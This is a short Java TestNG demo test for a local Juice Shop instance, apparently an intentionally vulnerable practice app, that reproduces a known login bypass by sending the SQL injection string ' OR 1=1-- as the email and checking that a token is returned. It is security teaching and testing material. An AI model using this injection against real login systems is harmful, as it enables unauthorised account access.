package juiceshop;

import org.testng.annotations.Test;
import static org.testng.Assert.*;
import static juiceshop.ApiClient.*;

/** Optional local learning demo. Not part of the normal regression suite. */
public class SecurityDemo {
    @Test(description = "SEC01: Demonstrate the intentional SQL injection in local Juice Shop")
    public void demonstrateLoginBypass() throws Exception {
        ApiClient api = new ApiClient();
        api.checkServer();
        expectStatus(api.login(newEmail(), "wrong-password"), 401);
        var response = api.login("' OR 1=1--", "wrong-password");
        expectStatus(response, 200);
        var auth = map(api.object(response).get("authentication"));
        assertNotNull(auth.get("token"));
        System.out.println("Known vulnerability reproduced: login accepted an SQL expression.");
        // A passing demo confirms the vulnerability. It does not mean the app is secure.
    }
}
